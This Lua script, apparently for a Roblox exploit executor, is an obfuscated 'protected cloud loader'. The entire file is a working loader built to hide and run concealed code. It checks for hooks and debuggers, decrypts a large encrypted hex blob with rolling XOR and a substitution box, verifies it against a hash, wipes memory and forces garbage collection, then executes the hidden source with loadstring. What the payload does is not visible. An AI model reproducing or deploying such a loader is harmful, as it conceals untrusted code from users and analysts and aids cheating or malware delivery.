-- =====================================================================
--  MUTANOX-BALL PROTECTED CLOUD LOADER v3.0
--  Polymorphic Rolling-XOR + Dynamic S-Box + FNV-1a + Anti-Hook + Zero-Trace
-- =====================================================================
return (function()
	local _G_LS = loadstring
	local _G_SC = string.char
	local _G_TC = table.concat
	local _G_GM = string.gmatch
	local _G_TN = tonumber
	local _G_RQ = request
	local _G_HR = http_request
	local _G_DBG = debug
	local _G_ISL = islclosure

	-- Camada Anti-Hook & Anti-Dump
	local function _CHK(fn)
		if type(fn) ~= 'function' then
			return true
		end
		if type(_G_ISL) == 'function' then
			local ok, res = pcall(_G_ISL, fn)
			if ok and res == true then
				return false
			end
		end
		if type(_G_DBG) == 'table' and type(_G_DBG.getinfo) == 'function' then
			local ok, info = pcall(_G_DBG.getinfo, fn)
			if ok and type(info) == 'table' and info.what == 'Lua' then
				return false
			end
		end
		return true
	end

	if not (_CHK(_G_LS) and _CHK(_G_SC) and _CHK(_G_TC) and _CHK(_G_RQ) and _CHK(_G_HR)) then
		return
	end

	local _X = bit32 and bit32.bxor or function(x, y)
		local r, p = 0, 1
		while x > 0 or y > 0 do
			local rx, ry = x % 2, y % 2
			if rx ~= ry then r = r + p end
			x, y, p = (x - rx) / 2, (y - ry) / 2, p * 2
		end
		return r
	end

	local _S = {20,210,95,125,56,38,83,195,169,87,2,93,50,213,251,245,138,201,165,215,146,22,145,242,203,135,18,142,171,6,186,25,16,27,136,216,84,96,147,205,73,167,64,0,80,40,229,91,173,88,193,94,126,176,34,247,254,43,154,206,28,112,150,131,130,121,26,224,140,119,204,143,181,14,226,109,214,179,182,71,116,244,85,99,62,117,221,239,223,118,230,249,133,58,192,79,86,81,48,217,68,76,141,236,3,104,97,161,200,156,148,19,13,219,183,234,103,163,33,29,53,191,240,246,158,187,49,152,124,132,144,110,120,198,185,238,172,225,253,70,113,37,137,170,8,24,12,42,10,45,4,15,61,75,177,101,111,36,72,32,35,194,78,237,65,30,139,127,102,151,149,60,98,232,255,5,252,69,55,190,211,235,212,233,160,115,153,31,67,168,159,7,105,46,250,52,209,227,189,9,231,243,89,228,77,51,128,199,208,82,92,106,202,90,222,178,162,100,114,59,21,123,180,218,66,74,129,57,44,134,157,175,164,107,207,23,41,197,174,1,155,248,54,166,184,220,108,63,39,241,11,47,122,17,196,188}
	local _V = {}
	for _idx = 1, 256 do
		_V[_S[_idx] + 1] = _idx - 1
	end

	local _K1, _K2, _K3, _K4, _EH = 15044, 33954, 155, 70, 2060666128
	local _D = [[
57b2abc3ea26a0c5429133efb8e28b820ad83f5fcfe1c3465d0da711e6565fc1871c09e3c06bbe406b9c22da939dce24
682941a9f62acb886299e0a4b0f06cd15306013b37120fab04e04849fa52e4afae5f5b937202eb66261658455a5efad6
8355245b1fcd8d4f922fa8745a7146e7f32e68b0be0c7e2e2f9a4d5c148b6417bfc635d7f36bc9f1dd815a789f5f34c5
88d7a795b30677561d51f056bb1cce838f88bd2cbfbc631e2d5398034481ce6a44c898bedd0550d4efe04dadf2736795
f253d60121f36f3f78a9b1416c3ad40fe17cb2798cc016d057f45b1e612023d78c4b7b26315e979de96a9ea89ee69de4
251b4a0b6db678d6e29b3275d34d724b86f0170caef7d94e632c1bfdbb399f4a16275664d94e5f4b9db1d86948c3b741
0995fef50a8fd606d1c2caf1e9d653405452cba6692d6ae2bcb10afffee79d7d6ba6cb904164e519da86a03ba992914a
2a688b257dfc4ff46e239ebee60d7bfd8c8db8fd6fce52cb877b98d08c6287119f4dec026e32bdbb709c09661f7ffcb1
41d971fe3744ce57fb71f55cee581d6b33d1826f71312fcfe161b19bebf05ea0fa3f749c87ea7120f8a1b1dead012997
eb779eb46b578fd86a8dd9ce764bc7c9a6b062e958bbd373fb943b983028d50534901df05d83500fd8c4666a50dffa95
05bb62c315bbcb526231e83379cef7e1ddce5c559dc8ad8526f98cbf3e63c46e7708d763d7247ae3cd615ededfbc3fba
bbf26e6c57119a435a67c16e600968b978e4af49a0180aff3493258f2127caeabf081c42b0a92aa5d16479051bd7ddca
11f9e66a6e4c3922ac463cc53e5cfb037cf768561baf34212c7e496df3a2d6daf4b68069e14d2082977f2d39b96f5016
aba91c81395cc1256bb41d54d929bb9d31254de2a775f92c3c70a376497a2a4ac598989910ffa87bc405eaa96f032a23
a4d36c4a6639d42def25147f92a7cca960dcd1eb938288b486ce0c02f1e741e5141e278764d2ef9b5c9d02c2c58443f7
727decf32859e149ccb09efb404536ba15fbb39b76c0f07c2c70b92dd26056006d456fd6ffca13d3f7b92fbf46d2e53f
297aad4470fff3dd736fe7f8d14d6fb60b456437816490f2dadecbfcdb3c63344f404fa38fa24eca823d88546b7fbde4
4340367fadd94349a018a63b73d88a9e39f758c509fb92da034c9ac67c0a177a6b594ea0a55bb1b703e2f8eed83f6ada
85b04f55eb3206bff54eeb6bd2c29a781c9d5c889970eebe428b8d369ff23bb89822c587afd5538723b9b916cae272fe
54b0986a6d0675e71778708e532dfff67d2ef5a23c5f2f6961f940c4f895d32843d658be6c0302cbf3cbfd66b85a6747
8361121f50af1e8adac04b5409a9531cf3708bba077703661fa6f96cae22f0c569a63826c934aaf11b46e487b4b1747a
3e1eae15622b344295117f5943a1c5166e0de23701547cc41b9073cec54a7ef7d5aa23ba769fe85734440a485a6677fb
867cd06cbef3d031ff6d97bbfffee35c8fdc86c04a88da0400e8ff54883162d9e6ba58ced0b4b2cd62b717201e5c0347
f9a0fea4829fc4d4cd35b535cb0d9af085cb76ca00370ed4b43955bd0c222ff27d01b126a43657d637b4f337d8df1130
6c29e2c23e2afc00989d5e700d98d224bfd6f1ace3c25cb61a5bf547993d1d56ed33cb05af3ed4b33128b6d36e25ede9
f409359cf96821837789f27651308a0361aa6c382b12055cadfe63b443e1366976e9c620dd16d04cd57d4a6f7b376179
010280f81d7ed045b0b3b530b734c5124e97061bba615f786a5ad8b25fda501461444f7cffb564594383f9ba929d4f8d
5a76a8426378ff87231dde6de670e9336906248ada8c197f6fc16deb0013d80aa58bafc2e6f1b9293a24f50d4e661d12
54dbb985bf70664a9bc69ca30c4889029478131263693de2d651414b1fb25085d2a3908015fb601768c5ec552e86f795
171331c2b5082b87cc8fa075d48a28cbdc7aad6d5fa2c917bdf10d31a57073f2d8e2621974b730cddf370722d1f8d3f3
71f04679e87dadb69816a5498837bdee72b9a67085e505c07a45fcf68b0be8761ded220de129e69e7e55e175efb97ac4
ae08defc300d4945efe2c4e7fe256fb4997688a49699581b8ecb86ede10febe9e8ac2690449f9f393b9d85f071ac62fa
aba396bf6efadee0b57a8ed0ce1061bc11e4930a5d7ff0165b8f513a24bbc2f7084a726206bc017fad3a8659bb97aca7
4df7c274d5161499db27041b76e2928177dbab2f14b29a5dfb77a636ba9f5b48e1297b6820e1e0c507c05695294a2bcc
9f71233762046dceca48604ed5ad912d928c641ce43ba6c6c5bdc32b8e31467cb1e8b3b91b898912cbc2fb0c4f74191e
3de3201ad51c83d34613101e43ad860c33515a9af89fb0d53a49e6b5ae277064fbbb032c52cfff0abc809b101651f2d5
81a69aa731c20d8b88976513d93be70c1cfdb1d8536f0257728825c332056cb0b391d3a15137df10789ce5d804b76297
d0b50df900f011536ca0c6f16daca09ad9305e580a8c046a1f18f1e6a10759cd45e294b5dca6ef7a6202237fe874d3b3
d070f8c8d8c327a353880fd2c3aa75c17da176feb4e619d3042690b00cebe9c871ae88d43829450a0177b5b5f5797c12
ea405f52459aac7fa96f61f6039675c0923627d0de1c3ae9bcde7a362644cf44089506f5ceee5b3bde4aa962701d5231
06e1266545bed2631140e3b517b7b61ee22b5c861099916fecb657f5bc91e5fe9620d928feb57dfde30507ef9fb61c68
fa4384d49ac84c2097549cf2917be6e13806e0ec4e46b180012c6b18ba8cbb152230d52cbdcb92dbe5f1aa27d0239fc8
311e1371ac198d79968b84929b4b4d44a16c91d812b95ef7a67b2869e3edf17d9f48525a2d27c7963467abbfa6edcfb4
567e2a7a5288642c8daf4d783b791ca2458455
]]

	local _PV = _X(_X(_X(_K1 % 256, _K2 % 256), _K3 % 256), _K4 % 256)
	local _K2M = (_K2 % 97) + 3
	local _K3B = _K3 % 256
	local _H = 2166136261
	local _T = {}
	local _I = 0

	for _HX in _G_GM(_D, '%x%x') do
		local _C = _G_TN(_HX, 16)
		local _M1 = (_K1 + (_I * 7) + ((_I % 31) * _K2M) + _PV) % 256
		local _KS = _X(_X(_M1, _K3B), (_K4 + (_I % 17)) % 256)
		local _SB = _X(_X(_C, _PV), (_K4 + _I) % 256)
		local _P = _X(_V[_SB + 1], _KS)
		_PV = _C
		_I = _I + 1
		_T[_I] = _G_SC(_P)

		-- FNV-1a 32-bit exact double arithmetic
		local _LO = _H % 256
		_H = (_H - _LO) + _X(_LO, _P)
		_H = (((_H % 256) * 16777216) + (_H * 403)) % 4294967296
	end

	for _idx = 1, 256 do
		_S[_idx] = nil
		_V[_idx] = nil
	end
	_S, _V, _D = nil, nil, nil

	if _H ~= _EH then
		for _idx = 1, _I do _T[_idx] = nil end
		_T = nil
		pcall(collectgarbage, 'step', 200)
		return
	end

	local _SRC = _G_TC(_T)
	for _idx = 1, _I do _T[_idx] = nil end
	_T = nil

	local _FN = _G_LS(_SRC)
	_SRC = nil
	pcall(collectgarbage, 'step', 200)

	if type(_FN) == 'function' then
		task.spawn(_FN)
	end
end)()
